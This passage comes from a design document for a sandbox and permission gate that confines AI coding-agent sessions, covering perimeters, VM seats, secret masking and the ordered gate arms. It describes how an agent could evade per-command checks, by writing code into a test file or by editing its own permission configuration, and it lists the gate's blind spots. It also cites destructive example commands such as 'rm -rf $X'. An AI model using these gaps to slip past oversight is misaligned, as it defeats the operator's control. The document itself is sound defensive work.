BUILD_STAMP  = { command = "date +%F" }              # run at open, OUTSIDE the box
```

- **Keys.** `grants_ro`, `grants_rw` (lists of paths, `~/` or absolute), `hide` (denied after every
grant), `docker` (`true` or `false`: the one capability that is not a path - a socket under the
session's owner root, served by the labelling proxy, never the engine's own socket; see
`docs/lifecycle.md` G6), `secrets` (the named secrets it may carry) and `env`. An env value is a string (a
constant), `{ file = "…" }` or `{ command = "…" }`; a value a file or a command gives is a
**secret**, masked in every slice the daemon reads back, because a value read from outside the box
is exactly what masking exists for. A constant with a secret's name is refused (`env_refusal`); a
computed one may carry that name, and the loader variables (`LD_*`, `DYLD_*`, `PATH`, `HOME`,
`SSH_AUTH_SOCK`) are refused whatever computes them.
- **The rules are `[boundary]`'s**: `~/.ssh` and every fenced store are never granted by any
spelling, a `.` or `..` must not climb, and the refusal names the file, the line and the key.
- **Project files narrow, they never widen.** A project's `[perimeter.<name>]` may `hide` and may set
  env constants; a `grants_ro`, `grants_rw`, `docker = true` or `secrets` there is refused (`a_project_perimeter_may_not_grant`),
  because a project file is one the sessions it governs can edit.
- **Secrets are named, and only `github` exists**: `gh auth token` run by the daemon outside the box,
  plus a git credential helper that answers `password=$GH_TOKEN` on github.com and nothing else. The
  wide level's default carries it; the tight level's carries nothing (`secrets_follow_the_perimeter`).
- **Where a grant, and an `env` pair, goes.** A seat on this box reads both off its own view. A
  remote placement and a firecode VM have no seat here, so `place_the_tools` asks the perimeter
  (`Perimeter::host_grants`, `Perimeter::env_pairs`) and hands the answers over on the spec, and the far
  side applies the table's rules again: `boundary::host_grants` refuses what a seat refuses (`~/.ssh`
  and every fenced store, the home, `/`, a project file's `grants_rw`) and `boundary::env_for_a_placement`
  refuses a loader variable whatever wrote it, with what it dropped on the placement's notes. A `~/`
  path is resolved on the MACHINE the view is for and not here, and the host says which paths it has
  and where they really are - `/var/run/docker.sock` is `/run/docker.sock` there - so a grant is bound
  where a program looks; one that machine does not have is dropped with a line on the notes rather than
  failing the open. A grant under `/run` binds over the fresh tmpfs that empties it, and the view links
  `/var/run` to `/run`, so one bind serves both spellings. The `hide` list does not cross, and neither
  does the named `secrets` grant, which stays the seat's injection. An env pair: a literal is spelled; a
  value whose PROVENANCE is a secret rides a channel that is not an argv - the descriptor a command's
  own secrets already use on a host, and a job's launcher file, which is a file on that machine - and a
  firecode VM, whose only channel is the one command string `firecode in` takes, refuses it by name
  instead of putting it on the host's `ps`.
- `/boundary` draws the perimeter a session actually got, including what a spawn had to be granted
  for it and why (`Perimeter::lines`).

### A child composes its parent's perimeter, and may only narrow it

A spawn's child starts from the spawning session's perimeter, at the tight level, and its own
children start from what IT got - so the chain never widens by accident:

1. **Narrowing is silent.** The child gets the parent's grants and hide list, the `subagent` table's
   `hide` (so a project's narrowing applies to every child, including one that names another table),
   and its own table's entries. A named table's `secrets` are honoured only if the parent carries
   them.
2. **Widening is a card, and no mode decides it.** `task { widen = { grants_ro = [...], grants_rw =
   [...], secrets = [...], because = "…" } }` names what the child needs beyond the parent's. What
   the parent does not already hold is put to the operator as an `AlwaysAsk` card - in the head, and
   through `leticode_asks`/`leticode_answer` for a bridge seat - with no standing rung, because a
   perimeter is one spawn's. `grant_perimeter` in `crates/tools/src/adjudicate.rs` is the one
   decision site; the card says the child starts from the parent's and that nothing has spawned yet.
3. **The answer is that child's alone.** A granted widening is carried in the child's `Config`
   (`Perimeter::widened`, recorded as `ro:<path>` / `secret:<name>` in its `subagent_run` row so a
   resumed child keeps it) and reaches its own children as an ordinary inherited grant. A
   grandchild asking for more meets its own card.
4. **Refused or unanswerable means nothing spawns**, and the model is told which paths it asked for
   and what the operator said. `task`'s `perimeter`/`widen` are refused by name in a runtime with no
   perimeter of its own, which is a fixture or an unseated tool registry.

### Three roles, as perimeters

The row's roles are expressible now, and they are **tables, not code** - there is no `reviewer`
branch anywhere. These three are the worked examples; the first is the default flow.

```toml
# A reviewer child: reads the checkout, runs the toolchain, and may comment on a PR - so it carries
# the token - but it cannot push, because a child's `credential.helper` is reset and the only
# helper it has answers for github.com's API through GH_TOKEN.
[perimeter.reviewer]
secrets = ["github"]
[perimeter.reviewer.env]
RUST_LOG = "warn"

# A coder child: commits only. No secret, no host access beyond the toolchain the tight level
# already reads, and the worktree's git dir granted by the seat, so `git commit` works and
# `git push` has no credential to answer with.
[perimeter.coder]
hide = ["~/datasets", "~/models"]

# A cleanup child: host access, at the operator's word and for one spawn. `~/.local/state` is
# outside every child's perimeter, so naming it is a widening: it raises the card, and the answer
# lands on that child only. Nothing in the file grants it, which is the point - a session cannot
# hand itself the host by writing a table.
```

```json
{"prompt": "remove the placements under ~/.local/state/letibot",
 "perimeter": "coder",
 "widen": {"grants_rw": ["~/.local/state/letibot"],
           "because": "this child removes placement directories and nothing else"}}
```

And the flow the row describes: the main session (allow-all, wide perimeter) spawns children in the
tight one; they commit on their branches and cannot push, so the only way their code reaches main is
the review queue and its gate. The main session keeps its credentials and can push directly - the
operator's "manual" mode, kept on purpose for when the queue itself is what is broken.

### The three seat levels: wide, tight, and the VM

**Wide** and **tight** are the perimeters above ([`[perimeter.<name>]`](#the-two-seat-levels-and-every-role-as-perimeters)).
The third is where the tools RUN, and it is decided before either is composed:

```toml
[seat]
default = "vm"      # vm (the default) or host
```

- **A seat with no head is a VM.** A package, a subagent, a queue gate: nobody is attached to
  answer a card, so the session gets a firecode guest. The guest IS the boundary, so the point
  inside it is `allow-all` and nothing there asks - `sudo`, `/etc`, the never-write list included -
  because it cannot reach this box: no host filesystem, no host processes, no host devices.
- **An interactive top-level session stays on the host**, at wide or tight. It is already under the
  operator's eyes, and the card is answered by the person it would be asking.
- **An ask beats the file.** `leticode_start { vm: true | false }`, `--vm`, `--host NAME` and
  `task { where: … }` are honoured as asked, and never second-guessed: a VM this machine cannot
  start is refused by name at the open, because reporting `host` would say a placement nobody
  chose.
- **A machine that cannot start a VM runs the seat here, with one warning.** `firecode` absent,
  `firecode doctor` failing, no `/dev/kvm`, or **every firecode tap held** - the box's `fccode*`
  interfaces with carrier, which counts a guest that died without giving its tap back: the session
  still starts, on the host, and the reason is one `seat_host` row - not an error and not a card,
  because a package that refuses to start is a package somebody switches off. The tap count is read
  off `/sys/class/net` and firecode's own run records (`crates/tools/src/firecode/taps.rs`) before
  anything is booted, so a start that would queue for minutes and die in `firecode up` never starts.
  A start that ASKED for the VM is not moved in silence: it is refused, naming who holds the taps,
  with `vm: false` as the way out. A daemon already holding the folder decides for a start that
  asked for nothing, so joining one is never refused over this default - a session joining a VM
  that is already up needs no tap of its own.
- **The way out is a host placement, and `host` is its one door**: a VM seat carries one tool
  that runs ONE command on this machine. At a point that admits everything the call is REFUSED -
  no card, the reason naming the host placement - because work that needs the host's perimeter (an
  `ssh` to another box included) is not for a VM, and a session's perimeter cannot widen mid-run.
  At `automode` it is judged at the host seat's point, so the card that a host seat would raise is
  raised. A whole session of host work is `leticode_start { vm: false }`, or `task { where: "host" }`
  for a child.

### `firecode_only`: a program that runs only inside firecode

It narrows what a session may run, so a project file may set it and the levels union. Two layers:

- **The seat denies the program.** At seat open the names are resolved on the host: each `PATH`
  entry, its symlink target, the package behind it, a Homebrew version directory, the install roots
  of the family (`~/.nvm`, `~/.volta`, `~/.fnm`, mise `installs/{node,pnpm,yarn,bun,deno}`,
  `~/.bun`, `~/.deno`) and every `node_modules/.bin` under the project. They go into the view's
  mask, so macOS denies read and exec (a copy cannot be made, a symlink or a `make` target meets
  the same file) and Linux leaves them out of the view. This is the guarantee. It does not parse.
- **`bash` routes the call.** The command is read through the shell grammar (nested `sh -c`,
  `env`, `exec`, `timeout`, `sudo`, `xargs`, `find -exec`, absolute and `node_modules/.bin` paths,
  scripts it can open). A call that runs a listed program goes to a firecode VM: on a Mac the
  project is mounted read-write (`--mount-rw`), one VM per repository per session, stopped when the session
  ends or after ten idle minutes. On Linux it is `firecode run`, and only the package manifests
  are fetched back with `firecode cp`. The result carries one line saying it ran in firecode.
  If firecode is not available the call is refused with the reason. It never runs in the seat.
- **The tree guard.** Before a routed call the project is snapshotted (tracked files outside
  `node_modules/`, untracked files, `.git/config`, `.git/hooks/*`, `.npmrc`). Afterwards only
  `node_modules/` and `package.json`, `package-lock.json`, `npm-shrinkwrap.json`,
  `pnpm-lock.yaml`, `yarn.lock` may differ. Anything else is put back and named in the result.
  A write to git hooks, git config or `.npmrc` is reverted and reported as REFUSED. The project is
  the nearest git repository holding the call's `cwd` inside the session's folder, so a workspace
  of many repositories routes each call to its own, and the VM mounts that repository alone. A call
  no repository holds is not routed.
- **What the analysis cannot see:** a `make` target or an npm script that calls the runtime, a
  command name built from `$VAR`, a script it cannot read (named in the result), other
  interpreters. Those fail at the seat's deny, not by routing. Background calls are refused.
  A file tool naming a denied path gets a sentence naming this key.

### The file tools obey the same perimeter

A view a command cannot reach is a view `read`, `write`, `edit`, `grep` and `glob` cannot reach
either (`crates/tools/src/exec/fence.rs`). The fence is built from the seat and the view that were
MEASURED at open, so it cannot be a second list that drifts from the shell's, and it is applied in
`HostBackend`'s own operations (`read`, `write`, `list`, `stat`) rather than in each tool — with
`ExecBackend::file_refusal` for the two that walk instead of read, because a walk whose every
`list` refused reports "nothing matched" about a path that is denied.

- A masked path is denied: the credential stores, the profiles, and every `[boundary] hide`.
- A tight view holds nothing else, so a path outside it is denied too, and a write under a
  read-only grant is denied while the read is not.
- The letibot store is the daemon's and every session's, so it is denied except this session's own
  `sessions/<id>/` — where its plugins live, and the session is the one that writes them.
- `~/.config/letibot` is denied whole, with ONE hole, and the hole is the ssh pair: `known_hosts`,
  which holds other machines' host public keys, and `keys/`, the per-host identity files the
  operator put there for letibot's own ssh to present. `ssh` opens the host keys before it
  authenticates and loads the identity file after, so a view holding one half and not the other
  refuses the connection at whichever it reached first — `hostkeys_find_by_key_hostfile … Operation
  not permitted`, or `Load key … Operation not permitted` and then `Permission denied (publickey)` —
  and never reaches the far machine; that is why the two are one rule and not two. The operator's
  own `~/.ssh` is a deny of its own and stays masked from every seat, and a path the operator
  granted inside the directory (from a card or `--grant-ro`) reads through the same hole;
  `providers.toml`, `permission.json`, `leticode.toml`, `hosts.toml` and the seed do not, and no
  write lands in any of it. The rule is `crates/tools/src/exec/config_dir.rs`, a list of what reads
  rather than of what does not, so a file added to the directory later cannot fall into it.
- A refusal is the sentence a command's absence note gives, and it names the key that would change
  the answer: `[boundary] hide` with the file and line that wrote it, `grants_ro`/`grants_rw` for a
  path outside a tight view, or the fact that no key reaches a credential store or the store itself.
  A refusal the model cannot act on is a refusal it retries.

Where a session has no boundary at all — a `leticode` seat with no shell — nothing MEASURED a view,
so there is no measured view to build the fence from, and the perimeter's own words are the view
instead: `ViewSpec::of_seat` renders the seat the table describes, and `FileFence::of` fences it
exactly as it fences a shell's. So the same `[boundary]` and `[perimeter.<name>]` composition holds
the five file tools a shell-less seat does have: the credential stores, the letibot store and every
`[boundary]`/`[perimeter] hide` are refused in a command's own sentence, a top-level seat reaches
the rest of the machine, and a child of it is the tight level — the narrowing, and the card a
widening raises, are the perimeter's and not a second list. What is still true of such a seat is
that no process is bounded: it runs no command for a boundary to go in front of, and the prompt and
the hub both say so.

### A grant widens both halves in one step, and a session owns what it creates

A grant answered on a card widens the SHELL's view (`HostBackend::grant_into_view`, which re-probes
the boundary) and the file tools' fence (`FileFence::granting`) in the same step: `read` asks the
fence and not the boundary, so a path bound in one and not the other is refused by the next call in
the boundary's own words — the operator answered `bash` on a directory and then `read` of the same
tree went out of the view again.

And a path a session's own command CREATED is the session's work, not a widening to ask about
(`crates/tools/src/created.rs`): a `git worktree add`, a `git clone` or a `mkdir -p` that leaves a
directory where there was none, under a place the command could write, joins the session's view
read-write with no card — and its children's, because the record is the session tree's. Detection is
a difference of directory listings taken before and after the call, not the command's own words: the
places watched are the view's read-write roots plus every bind-mount source the command hands a
container (`docker run -v SRC:DST`, `--volume`, `--mount source=…`), and a directory whose mtime moved
is read for what appeared inside it. It cannot see a creation in a place it did not watch, anything a
container wrote where it was given no bind mount, a creation by a BACKGROUND command (the scan runs
when the call ends), or a write INTO a file that already existed.

## 4l. The order the gate decides in

`AdjudicatedGate::admit`, in order. Each arm is a rule, not an implementation detail, and the
numbers are the ones the arms carry in the code:

0. **The breaker**, before anything else asks anything: three consecutive refusals in one task
   direction and the loop stops - `Escalate { to: human }`, `NotRun`, no adjudicator consulted.
1. **Layer A's refusals.** (1a) `BaselineVerdict::NotRun` first (an action nobody could read is not
   one anybody can decide about), refused as `Unavailable` by `boundary:normaliser` - except at a
   point that admits everything, where an unreadable command goes on and the row says it ran unread.
   (1b) `Tier::Blocked`, refused as `deny_and_tell` by `boundary:flow`.
2. **The never-write list** (§3), `boundary:host`. The oracle is still asked and its answer recorded:
   an oracle that would admit a call touching the operator's ssh material is a calibration fact,
   invisible unless this path records a verdict.
3. **An access the point does not seat.** `Disposition::Absent` refuses by name before any rule is
   read, so a tool kept across a move to `read-only` is admitted by nothing.
4. **The `permission` config**, evaluated before the point: `deny` refuses, `allow` admits, `ask`
   falls through. A `bash` command is tested segment by segment, a compound the splitter cannot read
   is asked rather than allowed, and an `allow` never settles a call on the always-ask list.
4a. **The session's own resource.** A call the tool has resolved to a job, a scope or a subagent THIS
    session started (`Tool::owns_target`) is admitted with no card at every point that seats exec, by
    `gate:owned`: the operator's ruling of 2026-12-03, a model is free to manage its own resources.
    Everything above still refuses it, and so do an always-ask a floor raised and the operator's own
    No to this very handle; the breaker neither stops it nor is told of it.
4b. **The session's own work**, at automode: a call whose every effect lands in the worktree, its
    scratch, a temp directory or a path its own command created is admitted by `gate:owned`, with no
    oracle called.
5. **The measured boundary** (§6): at `writes-allowed`, a command that crosses nothing is admitted
   with no card, by `gate:boundary`, and the operator is told rather than only recorded. Never a
   look, which has no card to raise.
6. **The point.** `Mode::admits_unasked` governs `Tier::MayApprove` and nothing else, so this arm
   cannot widen what a point may not. Exec is excepted unless the mode follows it, and a look that
   may not ask reaches this arm only as a read.
7. **A review-queue seat's probe** (§4k), by `gate:reviewer`: a point that admits exec, a call off the
   always-ask list, every intent read (never `Unknown`), and nothing written outside the clone and
   its own scratch. Never a look.
8. **An approved shape**: the parse with its literals holed, so two greps are one approval and
   `sed -n` is not `sed -i`. By `gate:shape`, and only at a point whose grants are per session.
9. **A session grant**, by `gate:session-grant`, read against the normalisation rather than the text,
   so a vehicle flag falls out of a grant taken over `git status`. 8 and 9 skip when the call runs
   project code on a host with no boundary, and a look may use neither.
10. **Nobody to ask.** A plugin layer's look is adjudicated and may not put up a card, so it stops
    here as `NotRun` with the sentence saying so.
11. **The decision.** At a point whose decider is a model, the model's admit *is* the decision, still
    bounded by the always-ask list, the earned scope and `Blocked`. Otherwise the adjudicator is
    asked. A selected option this request did not offer is refused as `NotRun` - it must not open the
    gate - and `Unavailable`/`Timeout`/`Cancelled` route to `OnTimeout`, which `request_for` always
    sets to `Deny`. The two rungs an answer can stand for are kept only where the ladder offered
    them: `allow_always` writes a rule, `allow_session` records a grant at a point whose grants are
    per session, and a rung that would record nothing says so in the row.

Every settled arm records a row and tells the model, and a denial carries the adjudicator's basis
unless the answer was a bare `Deny`, in which case the model is told the reasoning stayed in the audit
row. A refusal the model cannot understand is a refusal it will retry.

### Who answered, for the two doors whose subject is letibot itself

Eleven arms decide *whether* a call may run. Two doors ask a question whose subject is letibot's own
configuration - `config`'s `show` and `propose` - and there the answerer is part of the rule,
because the file they are about is the one that decides what runs unasked. Both are raised directly
against the adjudicator as `AlwaysAsk` with `always_ask_options()`, so no mode admits them, no session
or always grant covers them and no guard model's `admit` stands in (arm 11 is not reached at all),
and the answer is then read for **who gave it**. `host_config`'s `set` is not this door: it is an
ordinary `Exec` call decided by the ladder, with its own requirement that a change names a reason
and the operator's words.

`human:<who>` is the operator and the only yes. Everything else is refused by name, with the answer
still recorded: `agent:<session>` is a session, a child or a bridge seat answering on somebody's
behalf (`crates/bridge/tests/bridge_answers.rs` is where that name is pinned), `model:`/`shadow:` is a
guard or the shadow judge, and `gate:*` is one of this gate's own arms. A refusal that did not say
*you are not the operator* would read as this gate's opinion, and the model would retry it.

What that buys: `~/.config/letibot` stays masked inside a session - a model that can edit its own
boundary, its own mode or its own `permission.json` grants itself everything - and a session still has
a way to say *this setting is wrong, here is the change and here is why*, with the diff in front of the
person who owns it.

### What a card offers

The ladder is computed once, in `AdjudicatedGate::request_from`, from the facts the recording site
reads, so the list and what an answer does cannot drift. `Offer` says what may be offered and why
something is missing.

| rung | id | offered when |
|---|---|---|
| this one | `allow_once` | always |
| this class, for the session | `allow_session` | the point's `grants` is `Session` *and* `Offer::session`: a grant taken now could cover a later call, which `Grant::covers` decides - it refuses an unresolved action before it looks at coverage, so a session grant over an unreadable command would cover nothing |
| always | `allow_always` | `derived_pattern` found a rule that would match: not for a heredoc, and not for a command with a segment that sets state for a later one |
| no | `deny` | always |
| no, and tell it why | `deny_and_tell` | always |

A point whose grants are `Once` has no session rung, and an answer naming one is refused as an
option the request did not offer: once means once, so the answer settles the call it was given
for. The rung names the programs the grant is keyed on - the one that does the work, or every
program a compound line runs except the ones that only change the shell (`cd`, `export`) - and
`Grant::covers` admits a later call only when every program THAT call runs is one of them. On a
host with no boundary a call that runs project code
offers neither standing rung, and the note says why (R98). Three other ladders are the same shape with
their own nouns: `view_grant_options` (read it, read and write it, no - read-only first, where Enter
lands; a WRITE refusal offers read-and-write first and no read-only rung at all, because the session
already reads the path), `memory_grant_options` (this once, up to this for the session, no) and `always_ask_options`
(allow this one, deny, deny and tell) - which has no standing rung at all, because an always-ask can be
admitted by a human this turn but never turned into a grant.

## 5. Open

Layers 2 and 3 and their seam are built: `crates/code/src/shell.rs`, `crates/tools/src/intent.rs`,
`crates/tools/src/authorise.rs`, and the gate. The four tiers, the always-ask list, the flow rule and
the earned scope are all code. What building them settled: the classifier sees `ModelBrief`, which has
no field holding the command as written; `NEVER_WRITE` survives, demoted to a first precheck that no
longer decides anything interesting; a hard list of destructive commands is deleted, and three
mechanisms keep a classifier from shrinking `ALWAYS_ASK` - the tier mints no `Adjudicable`, the gate
refuses to record a class grant for one, and the prompt does not offer a standing-grant option.

The audit row is not `(action, decision)`: it is the normalised action, the trail, the verdict and the
override, as separate values. The disagreements are the training signal and the agreements are the
denominator, since a corpus of only overrides is a biased sample. `AdjudicatedGate.log` holds the rows
**in memory** - the durable journal belongs to `letibot-sessionlog` and wiring it there is not done,
which is the one open item whose cost grows while it waits, because every day without the table is a
day of decisions that cannot be recovered. The row also has no wall-clock timestamp
(`letibot-transcript` does not stamp items), no record of which model build answered, and no
after-the-fact outcome.

What layer 1 must guarantee for layer 2 to mean anything: a resolved parse is not a resolved meaning.
A grammar reads text; a shell resolves a bare command name through aliases, functions and `PATH`, none
of which are in the text. So `intent::ShellTrust` defaults to `Unknown`, under which a **bare** name is
unresolved and the command is `not_run`; an absolute path is not shadowable and is unaffected. The gap
is small because `exec/host.rs` already spawns `/bin/sh -c`: non-interactive and non-login, so no rc
file is read, and `/bin/sh` is `dash` here, which reads `$ENV` only when interactive. Two requirements
remain before `Surroundings::with_pinned_shell` can honestly be called: `env_clear()` before the
explicit `env` pairs, so `PATH` is pinned rather than inherited; and unset `BASH_ENV`, `ENV`,
`SHELLOPTS`, `BASHOPTS`, because `BASH_ENV` **is** sourced by bash for non-interactive shells, so a
distribution where `/bin/sh` is bash has a real injection point this box does not. Stated as a
requirement rather than assumed, because a requirement crosses a merge where an assumption does not.

Still open: **how a denial is presented without becoming a nag** (§4b requires every denial to surface;
`DenialNotice` carries `BreakerState` so a head can collapse repeats, and nothing does yet); **where
the transcript edge is enforced** (`shell::Stage::stdout_surfaces` is the structural half, and
`Baseline::of_paths` covers the path-shaped tools by *reproducing* the rule rather than by sharing an
edge - two implementations of one invariant is how invariants stop agreeing); **the durable corpus**;
and **the model itself**, which is not built here - the seam takes an `AuthorisationOracle`, the fake
is `ScriptedOracle`, and what a real one needs is written into that trait: a `ModelBrief` and never a
string, a `budget()` it is abandoned for overrunning, and a `scope()` earned by measurement rather
than granted by assumption.

## 6. D16 and R98 - the boundary decides, and where there is none the test *is* the program

Both rulings are the operator's, and everything above still describes the machinery: what changed is
**how often it is reached**. A package session on a remote host at `writes-allowed` asked over a
hundred times across one brief, and a session on the operator's own box was no better.

> *"the thing is - agent can write any code in the test file and then do the test. the only real
> defense is cgroups and namespaces. the rest is theater."*

A per-command ruling inside a confinement that letibot has **measured** protects nothing a freshly
written test could not do instead - and that test is a `write`, which `writes-allowed` already admits.
The card was not buying a decision; it was buying a keystroke.

### What is admitted, and by what test

At `writes-allowed`, an `Access::Exec` call is admitted with **no card** when all four hold
(`adjudicate::admits_inside_the_boundary`, the arm labelled D16):

1. **The backend's confinement is measured and holds** - `Boundary::encloses`: every required namespace
   entered, **both seals `Held`** rather than merely not-open, and the boundary's egress the empty
   network namespace. The seal clause is stricter than `Boundary::complete` on purpose, and the reaper
   arrives with the process host or not at all.
2. **The call needs no egress.** No `network` intent, and the boundary denies egress anyway - both,
   because either alone leaves a door. `curl`, `cargo fetch`, `git push` and `npm install` all still
   ask. (`cargo fetch` did not carry a `network` intent until this slice: the table in `intent.rs`
   named `install`/`publish`/`add`/`update` and not `fetch`, so a gate asking *does this need the
   network?* answered no about the one command whose whole job it is.)
3. **No grant would have to widen the view.** Every region layer A placed is inside the session's own
   work: `Region::is_outside` is the tree's one answer to that question, reused rather than restated.
   `rm -rf target` is inside; `rm -rf ~/other`, `echo x > /etc/motd` and `rm -rf $X` are not, and still
   ask.
4. **Not an always-ask tier.** `Mode::admits_unasked` refuses `AlwaysAsk` at every point whatever the
   boundary, and `Blocked` is refused before the mode is read at all.

The row says why - `by: gate:boundary`, basis beginning *"admitted: inside the measured boundary
(D16)."* and naming the mechanism that measured it (`bubblewrap 0.11.1`) - and the operator is **also
told**, which the row alone could not do: the audit rows are read by `/gate` and by the corpus, and
neither scrolls while the work happens. One transcript line per admission - `HubAdmissions` collects it
from the gate and `Harness::flush_gate_admissions` writes it at the round boundary, after the round's
results and never between a call and its result.

What still asks: `curl`, `cargo fetch`, `npm install` and `ssh host` (egress, and the boundary would
deny it, so the card is where a wider view is decided); `git push` (the same, plus
`version_control_publish`); `gh …` (the credential tier); `sudo`, a delete outside the project and a
host never seen (the always-ask list, which holds at every point but `allow-all`); a command naming
a path outside the checkout (the region test); and **anything on an unconfined host**, where no
boundary means the per-command ruling is the only defence there is. The macOS host shell, an
unconfined Linux host and a probe that did not answer are all that last row:
`AdjudicatedGate::with_boundary(None, refusal)` is the whole of that state, and none of this fires.

`writes-allowed` only, which is the ruling's own sentence: `allow-all` already admits exec unasked by
its own definition, and `automode`/`automode-edits` still ask because at those points the question is
answered by a **model**, not a card - what D16 removes for the operator (an interruption) is something
those points do not have. Narrowing what an oracle is asked about would be a calibration change, and
the ruling did not make one.

Measured over every decision these boxes ever took (187,930 rows, 161,097 with a command, through
`corpus_replay::unasked`, so the instrument cannot go on answering after the gate has stopped): 270
cards were answered at `writes-allowed` and **80 of them (30%)** a measured boundary would have settled
with nobody asked - 69 of 251 on the mac, 11 of 18 on lab2x1.

### R98 (1) - where there is no boundary, the test file *is* the program

The same sentence read backwards. On a host with **no** measured boundary, a `bash` call whose stages
run a test runner, a build that executes project code, or a script in the checkout is **not settled by a
session grant, an approved shape or a `permission` rule**: it asks every time, and the card says why
(*"asks every time: it runs code the agent wrote (`cargo test`), and this host has no boundary - a grant
cannot stand in for the file that will exist by the next run"*).

**There is no setting for it, because it is not a preference.** The one fact the rule reads is the one
the session's open measured - `AdjudicatedGate::with_boundary(Some(boundary), _)` or `None` - and
`with_boundary(None, …)` is the whole of *no boundary*: the macOS host shell, an unconfined Linux
session and a probe that did not answer all arrive as that `None`. Nothing in the gate asks the kernel
which platform it is on, which is also what makes it provable on a Linux box: handing the gate `None`
IS the Mac's case. `a_host_with_no_measured_boundary_asks_with_nothing_switched_on` does that, and then
hands the same gate a measured boundary and shows the same command admitted by `gate:boundary` instead.

A `leticode.toml` that still carries the retired `[permissions] ask_unconfined_code` is refused by
name, the way every key this build does not know is: the key did nothing the boundary fact does not
already decide, so a file keeping it would be a file believing it still had a say.

What counts (`crates/tools/src/project_code.rs`): `cargo test|run|build|bench|check|clippy`
`|nextest|miri|doc-test` (a build script is project code and runs on `check` too), `pytest`, `py.test`,
`tox`, `nox` and `python -m pytest|unittest|tox|nose|nose2|doctest`, `go test`,
`npm`/`yarn`/`pnpm`/`bun` `test` and `run`, `make`/`gmake`/`just`/`task`, an interpreter handed a path
in the checkout, and any program that is itself a path (`./scripts/test.sh`). Wrappers - `sudo`, `env`,
`timeout` - are unwrapped first, because that is where a runner goes to hide. A system binary is not
project code (`/bin/sed` is `sed`); a toolchain under `~/.local/bin` (mise's shims) reads as one, which
is the narrow direction and is stated rather than found.

How it binds, at three places that must agree: the ladder offers no standing rung (`Offer`), the three
arms that honour a standing answer skip it (session grants, the shape cache, the `permission` config's
`allow`), and the two that would write one refuse. An answer naming a rung that was not offered is
refused by the gate's own option check, so an older head cannot push one through either. It does not
touch the tier, the boundary, or any command that is not this: `git status`, `cargo fmt`, `grep` and the
rest keep their ladders, their grants and their shape cache - which the tests pin in the same breath,
so a fix that narrowed every ladder would fail rather than pass quietly.

What the rule costs, measured on the same corpus before it was turned on (settles = rows a standing
answer decided; would ask = the subset at a point whose exec disposition is `Ask`):

| runner | mac: settles | mac: would ask | all hosts: settles | all hosts: would ask |
|---|---:|---:|---:|---:|
| `cargo test` | 378 | **24** | 2,960 | **575** |
| a program in the checkout (`./scripts/…`) | 137 | **137** | 176 | **176** |
| `cargo clippy` | 124 | 0 | 322 | 18 |
| `cargo build` | 115 | **4** | 485 | **98** |
| `go test` | 44 | 0 | 136 | 3 |
| `cargo check` | 20 | **3** | 475 | **74** |
| a script in the checkout (`bash scripts/…`) | 15 | **3** | 110 | **39** |
| `python3 -m pytest` | 1 | 0 | 1 | 0 |
| `cargo run` | 0 | 0 | 6 | 3 |
| **total** | **834** | **171** | **4,671** | **986** |

171 cards on the mac's record, 137 of them the session's own programs (`./scripts/…`, `target/debug/…`),
the case the ruling is about, and 24 `cargo test`. Most of the 834 stays free because it is at
`allow-all`, where nothing was asked anyway - and `allow-all` is not an exception to this rule, it is
outside it: the point admits exec by its own disposition, before any standing answer is consulted. So
a box already at `allow-all` did not get noisier; a box at `writes-allowed` gained 24 `cargo test`
cards on the mac's record. Half 2 is designed to take those away again - a Mac session inside a
measured seatbelt boundary is admitted by D16 (§4k) - and §4k now says where that is measured.
